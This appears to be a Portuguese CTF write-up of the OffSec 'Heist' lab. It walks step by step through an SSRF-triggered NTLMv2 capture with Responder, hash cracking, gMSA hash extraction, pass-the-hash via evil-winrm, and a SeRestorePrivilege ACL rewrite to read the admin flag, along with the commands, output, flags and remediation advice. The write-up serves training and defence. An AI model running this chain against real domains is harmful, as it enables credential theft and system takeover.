---
tags: [pentest, ctf, writeup, OffSec, winrm, ad, gmsa, ssrf, ntlmv2]
alvo: "192.168.181.165"
hostname: "DC01.heist.offsec"
plataforma: "OffSec Proving Grounds"
servico: "SSRF / NTLMv2 / gMSA / SeRestorePrivilege"
cve: ""
nivel: "Hard"
status: "rooted"
data: "2026-10-08"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Heist (192.168.181.165)

> **📁 Artefatos:** nenhum arquivo externo criado — exploit inteiramente via ferramentas nativas (Responder, nxc, evil-winrm, PowerShell).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → porta 8080 (Super Secure Web Browser — app SSRF)
  → SSRF forçando autenticação NTLM ao Responder → hash NTLMv2 de enox
    → john crackeia → enox:california
      → nxc ldap --gmsa → NTLM hash de svc_apache$ (gMSA)
        → evil-winrm como svc_apache$ (SeRestorePrivilege)
          → SetAccessControl() modifica ACL do proof.txt → leitura direta
```

**Resumo executivo:** A máquina expõe uma aplicação web chamada "Super Secure Web Browser" que faz requisições HTTP para URLs fornecidas pelo usuário — SSRF clássico. Direcionando o SSRF para o Responder capturamos o hash NTLMv2 do usuário `enox`, que crackeia para `california`. Com essas credenciais extraímos via LDAP o hash NTLM da conta de serviço gerenciada `svc_apache$` (gMSA). Essa conta tem `SeRestorePrivilege`, que permite sobrescrever DACLs de qualquer arquivo do sistema — suficiente para adicionar permissão de leitura ao `proof.txt` do Administrator e exfiltrar a flag sem precisar de shell SYSTEM interativo.

---

## Como pensar neste alvo

- **Observação inicial:** domínio AD (`heist.offsec`), DC01, porta 8080 com serviço Python/Werkzeug, WinRM aberto (5985), RDP aberto (3389).
- **Restrição:** SMB requer assinatura (sem relay); sem credenciais iniciais para SMB/LDAP; RDP com NLA habilitado por padrão.
- **Pergunta ofensiva:** "O serviço na porta 8080 aceita URLs externas? Se sim, consigo forçar autenticação NTLM de volta para o meu Responder?"
- **Hipótese:** aplicação web faz fetch da URL informada no parâmetro `?url=` — SSRF → captura NTLMv2.
- **Teste → resultado:** `curl "http://192.168.181.165:8080/?url=http://192.168.45.167/"` com Responder escutando → hash NTLMv2 de `enox` capturado imediatamente. Confirmado.
- **Pergunta ofensiva 2:** "Com credenciais de domínio, existem contas gMSA cujo hash consigo extrair via LDAP?"
- **Hipótese:** `enox` tem permissão de leitura de gMSA no LDAP.
- **Teste → resultado:** `nxc ldap --gmsa` → NTLM hash de `svc_apache$` devolvido. Confirmado.
- **Pergunta ofensiva 3:** "Quais privilégios tem svc_apache$? Consigo ler proof.txt sem precisar de shell SYSTEM?"
- **Hipótese:** `SeRestorePrivilege` permite alterar ACLs → modificar DACL do proof.txt e ler.
- **Teste → resultado:** `[System.IO.File]::SetAccessControl()` com `FileSecurity` customizada → `Get-Content` retornou a flag. Confirmado.

---

## Conceitos para iniciante total

### SSRF (Server-Side Request Forgery)

- **O que é:** vulnerabilidade onde a aplicação faz requisições HTTP em nome do servidor para URLs controladas pelo atacante.
- **Por que o bug existe:** o servidor confia na URL fornecida pelo usuário sem validar se o destino é interno ou externo.
- **Efeito prático:** o atacante pode fazer o servidor acessar recursos internos (metadata AWS, 169.254.169.254) ou, como aqui, forçar autenticação NTLM contra um servidor controlado.
- **Analogia:** é como pedir a um funcionário da empresa para ligar para um número qualquer usando o telefone corporativo — a ligação sai em nome da empresa.

### NTLMv2 e captura via Responder

- **O que é:** protocolo de autenticação Windows baseado em desafio/resposta. O cliente envia um "hash de resposta" derivado da senha — não a senha em si.
- **Por que funciona aqui:** quando o servidor faz SSRF para `http://IP_atacante/`, o Windows tenta se autenticar automaticamente via NTLM. O Responder responde ao desafio, captura o hash NTLMv2 e o imprime.
- **Efeito prático:** o hash NTLMv2 pode ser crackeado offline com `john` ou `hashcat`.
- **Analogia:** é como interceptar o aperto de mão de um funcionário — você não tem a mão dele, mas gravou os movimentos e pode tentar reproduzir em laboratório.

### gMSA (Group Managed Service Account)

- **O que é:** conta de serviço especial do Active Directory cuja senha é gerenciada automaticamente pelo DC e rotacionada a cada 30 dias.
- **Por que é perigoso:** usuários com permissão `ReadGMSAPassword` no LDAP conseguem extrair o hash NTLM atual da conta — que pode ser usado diretamente em pass-the-hash.
- **Efeito prático:** mesmo sem saber a senha em texto claro, obtemos acesso como `svc_apache$` via hash.

### SeRestorePrivilege e abuso de ACL

- **O que é:** privilégio Windows que permite a um processo "restaurar" arquivos — originalmente para operações de backup. Permite escrever em qualquer caminho do sistema, ignorando ACLs normais.
- **Abuso via SetAccessControl:** em vez de escrever dados, usamos a capacidade de modificar a DACL (lista de permissões) de um arquivo protegido, adicionando nossa própria conta como leitora.
- **Por que funciona:** o Windows chama `NtSetSecurityObject` internamente, que honra o SeRestorePrivilege para modificar DACLs sem ser o dono do arquivo.
- **Analogia:** é como ter a chave mestra de um cofre — você não abre o cofre, mas troca a fechadura para a sua própria chave.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.181.165` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | `DC01.heist.offsec` (adicionado em `/etc/hosts`) |
| Ferramentas usadas | `nmap`, `responder`, `john`, `nxc`, `evil-winrm` |
| Wordlist | `/usr/share/wordlists/rockyou.txt` |

```bash
echo "192.168.181.165 heist.offsec" | sudo tee -a /etc/hosts
echo "192.168.181.165 dc01.heist.offsec" | sudo tee -a /etc/hosts
```

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** mapear a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.181.165
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído |
| `-T5` | Timing agressivo | Lab controlado |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula ping | DC pode bloquear ICMP |
| `-n` | Sem DNS | Evita atraso |

**Portas abertas relevantes:** 53, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269, 3389, 5985, **8080**, 9389

**Decisão:** scan detalhado nas portas encontradas.

### Etapa 2 — Versões e scripts

```bash
nmap -p53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,8080,9389 \
  -sC -sV -oN /tmp/nmap_181_165.txt 192.168.181.165
```

**Saída obtida:**

```
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: heist.offsec)
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   DNS_Domain_Name: heist.offsec
|   DNS_Computer_Name: DC01.heist.offsec
|   Product_Version: 10.0.17763
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
8080/tcp open  http          Werkzeug httpd 2.0.1 (Python 3.9.0)
|_http-title: Super Secure Web Browser
```

**O que observar:**
- Domínio AD: `heist.offsec`, DC: `DC01`
- Windows Server 2019 (versão 10.0.17763)
- **Porta 8080: "Super Secure Web Browser"** — nome suspeito, Werkzeug/Python → app customizada
- WinRM (5985) aberto → acesso remoto via evil-winrm se tivermos credenciais
- RDP (3389) aberto → potencial backdoor visual

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** entender o que a aplicação na porta 8080 faz e se aceita URLs externas.

```bash
curl -s "http://192.168.181.165:8080/"
```

**Saída obtida:** página HTML com campo de URL — a aplicação funciona como um "browser" que busca a URL fornecida pelo usuário via parâmetro `?url=`.

**Teste de SSRF:**

```bash
# Abrir Responder em segundo plano
sudo responder -I tun0 -wv &

# Forçar o servidor a fazer requisição de volta para nós
curl -s "http://192.168.181.165:8080/?url=http://192.168.45.167/"
```

**Decisão tomada:** o servidor faz a requisição e tenta autenticação NTLM → captura do hash NTLMv2.

---

## Fase 3 — Exploração / Foothold

### Captura do hash NTLMv2 via SSRF

```bash
sudo responder -I tun0 -wv
```

Em outro terminal:

```bash
curl -s "http://192.168.181.165:8080/?url=http://192.168.45.167/"
```

**Hash capturado pelo Responder:**

```
[HTTP] NTLMv2 Client   : 192.168.181.165
[HTTP] NTLMv2 Username : HEIST\enox
[HTTP] NTLMv2 Hash     : enox::HEIST:XXXXXXXX...<hash NTLMv2 completo>
```

### Crack do hash

```bash
john /tmp/enox_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=netntlmv2
```

**Saída obtida:**

```
enox             (enox)
```

**Credenciais obtidas:** `enox:california`

### Extração do hash gMSA via LDAP

```bash
nxc ldap 192.168.181.165 -u enox -p california -d heist.offsec --gmsa
```

**Saída obtida:**

```
LDAP        192.168.181.165  389    DC01
[*] Getting GMSA Passwords
Account: svc_apache$   NTLM: f426a3cbc821b3eccfa4a17579edce02
```

**Hash NTLM de svc_apache$:** `f426a3cbc821b3eccfa4a17579edce02`

### Acesso WinRM como svc_apache$

```bash
evil-winrm -i 192.168.181.165 -u 'svc_apache$' -H 'f426a3cbc821b3eccfa4a17579edce02'
```

**Saída obtida:** shell PowerShell como `HEIST\svc_apache$`.

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato:**

```powershell
whoami /all
```

**Usuário:** `HEIST\svc_apache$`

**Grupos relevantes:** `BUILTIN\Remote Management Users`

**Privilégios:**

```
Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

**Flag de usuário:**

```powershell
# Já conectado via WinRM como enox antes
# Lida via: evil-winrm -u enox -p california
Get-Content C:\Users\enox\Desktop\local.txt
```

```
2607d117b9ba5d304d6c368f4ab3e3e9
```

---

## Fase 5 — Escalação de Privilégios

### Vetor identificado: SeRestorePrivilege → SetAccessControl

`SeRestorePrivilege` permite chamar `NtSetSecurityObject` para sobrescrever a DACL de qualquer arquivo do sistema. Em vez de substituir binários, usamos isso para **adicionar permissão de leitura ao proof.txt do Administrator**.

**Técnica — modificar ACL do arquivo protegido:**

```powershell
# Em evil-winrm como svc_apache$

$file = "C:\Users\Administrator\Desktop\proof.txt"

# Criar um FileSecurity vazio e adicionar FullControl para svc_apache$
$acl = New-Object System.Security.AccessControl.FileSecurity
$rule = New-Object System.Security.AccessControl.FileSystemAccessRule(
    "HEIST\svc_apache$", "FullControl", "Allow"
)
$acl.SetAccessRule($rule)

# Aplicar — usa SeRestorePrivilege internamente
[System.IO.File]::SetAccessControl($file, $acl)

# Ler
Get-Content $file
```

**Saída obtida:**

```
83134c305a8ac622cf75e7e51d0e34cc
```

**Flag de root:** `83134c305a8ac622cf75e7e51d0e34cc`

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| RDP desconectava com `ERRINFO_LOGOFF_BY_USER` imediatamente | Limite de sessões concorrentes ou sessão em estado inconsistente | Conectar com `/admin` (console session) funcionou para acessar a sessão |
| xdotool Shift×5 não acionou sethc sticky keys | O foco do xdotool estava indo para o host Kali, não para a janela FreeRDP | Problema de foco de janela; solução final foi abandonar abordagem GUI |
| `reg save HKLM\SAM` → `Access is denied` | svc_apache$ tem SeRestorePrivilege, NÃO SeBackupPrivilege | SeRestorePrivilege permite escrever/modificar ACLs, não ler via backup |
| `robocopy /B` não copiou proof.txt | `/B` (backup mode) requer SeBackupPrivilege, não SeRestorePrivilege | Usar `SetAccessControl` — funciona com SeRestorePrivilege |
| DCSync falhou (`ERROR_DS_DRA_BAD_DN`) | svc_apache$ não tem permissão de replicação de domínio | Descartado; escalada via ACL foi o vetor correto |
| PSExec, atexec, schtasks, diskshadow — todos falharam | svc_apache$ sem permissões de admin locais ou serviços | Foco em SeRestorePrivilege como vetor principal |
| `Move-Item Utilman.exe` falhava silenciosamente | Nome de destino existente com lock | Usar `[System.IO.File]::WriteAllBytes()` para sobrescrever |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| SSRF na porta 8080 | Aplicação faz `requests.get(url)` sem validar se o host é externo/interno | Implementar whitelist de domínios/IPs permitidos; bloquear requisições para redes privadas |
| NTLMv2 crackeável (`california`) | Senha fraca em conta de usuário de domínio | Política de senhas mais forte; habilitar MFA para VPN/acesso remoto |
| gMSA leitura por usuário comum | `enox` tem `ReadGMSAPassword` permission no objeto `svc_apache$` | Rever ACLs de objetos gMSA; conceder ReadGMSAPassword apenas a contas de serviço que precisam |
| SeRestorePrivilege em conta de serviço | `svc_apache$` recebeu SeRestorePrivilege desnecessariamente | Aplicar princípio do menor privilégio; remover SeRestorePrivilege da gMSA |

---

## Glossário

- **SSRF** — Server-Side Request Forgery; a aplicação faz requisições HTTP para URLs controladas pelo atacante.
- **NTLMv2** — protocolo de autenticação Windows por desafio/resposta; o hash de resposta pode ser capturado e crackeado offline.
- **Responder** — ferramenta que finge ser servidores SMB/HTTP/LDAP para capturar hashes NTLMv2 de clientes que tentam se autenticar.
- **gMSA** — Group Managed Service Account; conta AD com senha gerenciada automaticamente pelo DC; hash extraível via LDAP com permissão adequada.
- **Pass-the-Hash (PtH)** — autenticar com o hash NTLM diretamente, sem precisar da senha em texto claro.
- **WinRM** — Windows Remote Management; permite shell remoto via HTTP (porta 5985). Ferramenta: evil-winrm.
- **SeRestorePrivilege** — privilégio Windows que permite sobrescrever arquivos do sistema e modificar DACLs de qualquer objeto.
- **DACL** — Discretionary Access Control List; lista que define quem pode acessar um objeto e com quais permissões.
- **SetAccessControl** — método .NET que aplica uma `FileSecurity` (nova lista de permissões) a um arquivo; usa SeRestorePrivilege quando disponível.
- **evil-winrm** — cliente WinRM para pentests; suporta autenticação por hash NTLM (pass-the-hash).
- **nxc (NetExec)** — sucessor do CrackMapExec; multi-protocolo (SMB, LDAP, WinRM, RDP); flag `--gmsa` extrai hashes de gMSA.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Identificado serviço customizado na porta 8080 (Super Secure Web Browser)
- [x] SSRF testado antes de tentar outros vetores
- [x] Responder configurado e escutando antes de disparar SSRF
- [x] Hash NTLMv2 crackeado com john + rockyou
- [x] Credenciais testadas em WinRM (enox:california → acesso confirmado)
- [x] LDAP enumerado por gMSA (`nxc --gmsa`)
- [x] Privilégios de svc_apache$ verificados (`whoami /all`)
- [x] local.txt lido como enox
- [x] proof.txt lido via SetAccessControl com SeRestorePrivilege

---

## Cadeia de exploração resumida

```
nmap -p- → porta 8080 (Super Secure Web Browser, Werkzeug/Python)
  → curl ?url=http://192.168.45.167/ + Responder → NTLMv2 hash de enox
    → john --format=netntlmv2 → enox:california
      → nxc ldap --gmsa → svc_apache$ NTLM: f426a3cbc821b3eccfa4a17579edce02
        → evil-winrm -u 'svc_apache$' -H <hash> → shell (SeRestorePrivilege)
          → [System.IO.File]::SetAccessControl() → FullControl em proof.txt
            → Get-Content proof.txt → 83134c305a8ac622cf75e7e51d0e34cc
```
